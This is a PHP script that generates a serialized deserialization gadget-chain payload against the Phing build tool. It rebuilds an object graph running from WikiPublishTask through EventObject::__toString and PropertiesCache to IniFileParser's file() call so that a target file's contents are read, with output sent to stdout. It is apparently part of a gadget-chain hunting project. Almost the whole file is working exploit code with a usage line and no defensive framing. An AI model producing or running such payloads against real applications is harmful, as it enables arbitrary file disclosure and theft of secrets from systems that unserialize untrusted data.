<?php
/**
 * PHP deserialization-chain payload generator
 * project: phing  chain: fr-f
 * chain: same → EventObject::__toString` → `method_exists` → concat casts `PropertiesCache` → `load` → `IniFileParser → IniFileParser.php:38` `file()
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fr-f.php > payload.ser
 */

namespace Phing\Task\Ext {
#[\AllowDynamicProperties]
class WikiPublishTask {
    public $project;
    public $location;
    public $description;
    public $target;
    public $taskType;
    public $taskName;
    public $wrapper;
    public $invalid;
    public $replacement;
    public $apiUrl;
    public $apiUser;
    public $apiPassword;
    public $id;
    public $title;
    public $content;
    public $mode;
    public $modeMap;
    public $curl;
    public $apiEditToken;
    public $cookiesFile;
}
}

namespace Phing\Listener {
#[\AllowDynamicProperties]
class EventObject {
    public $source;
}
}

namespace Phing\Type\Selector\Modified {
#[\AllowDynamicProperties]
class PropertiesCache {
    public $cachefile;
    public $cache;
    public $cacheLoaded;
    public $cacheDirty;
}
}

namespace Phing\Io {
#[\AllowDynamicProperties]
class File {
    public $path;
    public $prefixLength;
}

#[\AllowDynamicProperties]
class IniFileParser {
}
}

namespace Phing\Util {
#[\AllowDynamicProperties]
class Properties {
    public $properties;
    public $fileParser;
    public $file;
}

#[\AllowDynamicProperties]
class DataStore {
    public $data;
    public $file;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v2 = (new \ReflectionClass('Phing\\Task\\Ext\\WikiPublishTask'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00*\x00project", "\x00Phing\\ProjectComponent\x00location", "\x00Phing\\ProjectComponent\x00description", "\x00*\x00target", "\x00*\x00taskType", "\x00*\x00taskName", "\x00*\x00wrapper", "\x00Phing\\Task\x00invalid", "\x00Phing\\Task\x00replacement", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiUrl", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiUser", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiPassword", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00id", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00title", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00content", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00mode", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00modeMap", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00curl", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiEditToken", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00cookiesFile"];
setp($v2, "project", null);
setp($v2, "location", null);
setp($v2, "description", null);
setp($v2, "target", null);
setp($v2, "taskType", null);
setp($v2, "taskName", null);
setp($v2, "wrapper", null);
setp($v2, "invalid", null);
setp($v2, "replacement", null);
setp($v2, "apiUrl", null);
setp($v2, "apiUser", null);
setp($v2, "apiPassword", null);
setp($v2, "id", null);
setp($v2, "title", null);
setp($v2, "content", null);
setp($v2, "mode", "append");
setp($v2, "modeMap", ["overwrite" => "text", "append" => "appendtext", "prepend" => "prependtext"]);
setp($v2, "curl", null);
setp($v2, "apiEditToken", null);
$v25 = (new \ReflectionClass('Phing\\Listener\\EventObject'))->newInstanceWithoutConstructor();
$v25->__props = ["\x00*\x00source"];
$v26 = (new \ReflectionClass('Phing\\Type\\Selector\\Modified\\PropertiesCache'))->newInstanceWithoutConstructor();
$v26->__props = ["\x00Phing\\Type\\Selector\\Modified\\PropertiesCache\x00cachefile", "\x00Phing\\Type\\Selector\\Modified\\PropertiesCache\x00cache", "\x00Phing\\Type\\Selector\\Modified\\PropertiesCache\x00cacheLoaded", "\x00Phing\\Type\\Selector\\Modified\\PropertiesCache\x00cacheDirty"];
$v27 = (new \ReflectionClass('Phing\\Io\\File'))->newInstanceWithoutConstructor();
$v27->__props = ["\x00Phing\\Io\\File\x00path", "\x00Phing\\Io\\File\x00prefixLength"];
setp($v27, "path", "/data/phpggc-hunt/projects/phing/exh/proof/frf-secret.ini");
setp($v27, "prefixLength", 1);
setp($v26, "cachefile", $v27);
$v30 = (new \ReflectionClass('Phing\\Util\\Properties'))->newInstanceWithoutConstructor();
$v30->__props = ["\x00Phing\\Util\\Properties\x00properties", "\x00Phing\\Util\\Properties\x00fileParser", "\x00Phing\\Util\\Properties\x00file"];
setp($v30, "properties", []);
$v32 = (new \ReflectionClass('Phing\\Io\\IniFileParser'))->newInstanceWithoutConstructor();
$v32->__props = [];
setp($v30, "fileParser", $v32);
setp($v30, "file", null);
setp($v26, "cache", $v30);
setp($v26, "cacheLoaded", false);
setp($v26, "cacheDirty", true);
setp($v25, "source", $v26);
setp($v2, "cookiesFile", $v25);
$v36 = (new \ReflectionClass('Phing\\Util\\DataStore'))->newInstanceWithoutConstructor();
$v36->__props = ["\x00Phing\\Util\\DataStore\x00data", "\x00Phing\\Util\\DataStore\x00file"];
$v37 = [];
$v37[0] = $v26;
setp($v36, "data", $v37);
$v39 = (new \ReflectionClass('Phing\\Io\\File'))->newInstanceWithoutConstructor();
$v39->__props = ["\x00Phing\\Io\\File\x00path", "\x00Phing\\Io\\File\x00prefixLength"];
setp($v39, "path", "php://stdout");
setp($v39, "prefixLength", 1);
setp($v36, "file", $v39);
$payload = [0 => $v2, 1 => $v36];

echo hunt_ws($payload);
}
